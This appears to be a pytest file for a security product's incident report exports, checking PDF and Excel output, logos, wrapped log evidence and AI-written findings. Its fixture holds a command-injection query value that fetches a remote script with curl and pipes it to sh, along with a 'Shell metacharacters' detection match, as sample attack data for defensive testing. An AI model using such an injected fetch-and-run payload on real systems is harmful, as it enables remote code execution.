"""PDF and Excel report exports: valid files, logo, wrapped text, AI investigation and markdown-only reports."""
import io
from datetime import datetime, timedelta, timezone
from types import SimpleNamespace

import pytest

from app.reports.auto import build_report_data
from app.reports.export import clean, to_pdf, to_xlsx

pytest.importorskip("reportlab")
openpyxl = pytest.importorskip("openpyxl")

T0 = datetime(2026, 12, 23, 9, 0, tzinfo=timezone.utc)
LONG = "host=$(curl http://198.51.100.7/x.sh|sh)&p=" + "A" * 300


def _report(with_data=True):
    inc = {"id": "INC-1", "title": "Remote Code Execution via Unsafe Shell from 203.0.113.34", "severity": "CRITICAL",
           "status": "INVESTIGATING", "attack_category": "EXECUTION", "mitre_technique": "T1059.001",
           "created_at": T0, "updated_at": T0}
    events = [{"id": f"e{i}", "timestamp": T0 + timedelta(seconds=20 * i), "source_ip": "203.0.113.34",
               "destination_ip": "10.0.3.50", "port": 443, "event_type": "WEB_EXPLOIT", "severity": "CRITICAL",
               "payload_json": {"method": "GET", "path": "/api/ping", "query": LONG, "status_code": 500,
                                "learned_detections": [{"pattern_id": "p", "name": "Shell metacharacters", "confidence": 0.9,
                                                        "matched": "$(curl"}]}} for i in range(12)]
    return SimpleNamespace(id="RPT-INC-1", title=inc["title"], incident_id="INC-1", severity="CRITICAL", status="INVESTIGATING",
                           threat_name="RCE", first_seen=None, last_seen=None, created_at=T0, updated_at=T0,
                           data_json=build_report_data(inc, events) if with_data else None,
                           markdown_content="# Old\n\n## Summary\n\nArrow → text\n\n- **Contain**: block it")


AI = {"model": "deepseek/deepseek-v4-flash", "confidence": 0.9, "executive_summary": "AI executive summary",
      "attack_narrative": "Narrative", "impact": "Impact", "root_cause": "Root cause", "recommendations": ["Patch it"],
      "hypotheses": [{"title": "Injection succeeded", "confidence": 0.8, "supporting_evidence": ["200 answers"]}],
      "indicators": [{"type": "IP address", "value": "203.0.113.34", "note": "Attacker"}],
      "response": {"containment_steps": [{"action": "SIMULATED_FIREWALL_BLOCK", "target": "203.0.113.34",
                                          "description": "Block the source", "risk_level": "LOW"}]}}


def test_pdf_is_a_designed_document_with_the_logo_and_ai_findings():
    pdf = to_pdf(_report(), AI)
    assert pdf.startswith(b"%PDF")
    from pypdf import PdfReader
    reader = PdfReader(io.BytesIO(pdf))
    text = "\n".join(p.extract_text() for p in reader.pages)
    assert "SENTRIX AI" in text and "AI executive summary" in text and "FIREWALL" in text
    assert "Log evidence" in text
    assert reader.pages[0].images, "the logo is drawn in the page header"


def test_xlsx_has_styled_wrapped_sheets():
    wb = openpyxl.load_workbook(io.BytesIO(to_xlsx(_report(), AI)))
    assert wb.sheetnames[:3] == ["Summary", "Sources", "Detections"]
    assert {"Indicators", "Hypotheses", "Timeline", "Response plan", "Log evidence"} <= set(wb.sheetnames)
    assert wb["Summary"]._images, "logo is placed on the summary sheet"
    logs = wb["Log evidence"]
    assert logs.freeze_panes == "A4" and logs.auto_filter.ref
    line = logs.cell(row=4, column=8)
    assert LONG[:20] in line.value and line.alignment.wrap_text
    assert logs.column_dimensions["H"].width == 80
    assert isinstance(logs.cell(row=4, column=1).value, datetime)  # real dates, not strings
    plan = wb["Response plan"]
    assert plan.cell(row=4, column=2).value == "SIMULATED_FIREWALL_BLOCK"  # the AI plan wins over the stored one


def test_markdown_only_reports_export_too():
    rep = _report(with_data=False)
    assert to_pdf(rep).startswith(b"%PDF")
    wb = openpyxl.load_workbook(io.BytesIO(to_xlsx(rep)))
    assert "Report" in wb.sheetnames


def test_clean_keeps_text_printable():
    assert clean("a → b × 2\x07") == "a -> b x 2"
    assert clean("x" * 20, 10) == "xxxxxxx..."
